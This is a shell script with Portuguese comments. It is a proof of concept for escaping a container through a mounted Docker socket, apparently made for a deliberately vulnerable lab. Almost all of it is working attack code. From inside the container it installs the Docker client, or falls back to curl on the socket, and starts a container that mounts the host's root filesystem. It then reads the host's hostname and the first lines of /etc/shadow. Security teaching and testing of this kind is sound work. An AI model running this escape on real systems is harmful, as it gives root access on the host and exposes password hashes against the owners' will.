#!/usr/bin/env sh
# =====================================================================
# PoC de FUGA DE CONTAINER (container escape) via Docker socket.
# =====================================================================
# Cenário: um atacante conseguiu executar comandos DENTRO do container
# 'lab-vuln-backend' (ex.: via RCE na aplicação). Como o compose
# vulnerável montou /var/run/docker.sock, ele fala direto com o daemon
# Docker do HOST e pode criar um container privilegiado montando a raiz
# do host — passando a ter root no host inteiro.
#
# Como reproduzir (a partir do host):
#   docker exec -it lab-vuln-backend sh /escape-poc.sh
# ou copie o conteúdo e rode dentro do container.
# =====================================================================
set -e

echo "[*] Estou dentro do container. Usuário atual:"
id

echo
echo "[*] O Docker socket do host está acessível?"
ls -l /var/run/docker.sock || { echo "socket NAO montado — ataque falha (bom!)"; exit 1; }

echo
echo "[*] Instalando cliente docker dentro do container..."
# Em node:latest (Debian) o docker-cli não vem; instalamos via apt.
apt-get update -qq && apt-get install -y -qq docker.io >/dev/null 2>&1 || \
  { command -v docker >/dev/null || { echo "sem docker-cli; usando curl na API"; USE_API=1; }; }

echo
echo "[*] PROVA DE FUGA: lendo /etc/shadow do HOST a partir do container."
echo "    Criamos um novo container montando a raiz do host (/) em /host"
echo "    e lemos um arquivo que só o root do host poderia ler."

if [ -z "$USE_API" ]; then
  docker run --rm -v /:/host alpine:latest \
    sh -c "echo '--- hostname do host ---'; cat /host/etc/hostname; \
           echo '--- 3 primeiras linhas de /etc/shadow do host ---'; \
           head -n 3 /host/etc/shadow"
else
  # Fallback: falar HTTP diretamente com o socket via curl.
  curl -s --unix-socket /var/run/docker.sock \
    -X POST "http://localhost/containers/create" \
    -H "Content-Type: application/json" \
    -d '{"Image":"alpine","Cmd":["cat","/host/etc/hostname"],"HostConfig":{"Binds":["/:/host"]}}'
fi

echo
echo "[!] Se as linhas acima apareceram, a FUGA foi bem-sucedida:"
echo "    código rodando no container leu arquivos privilegiados do HOST."
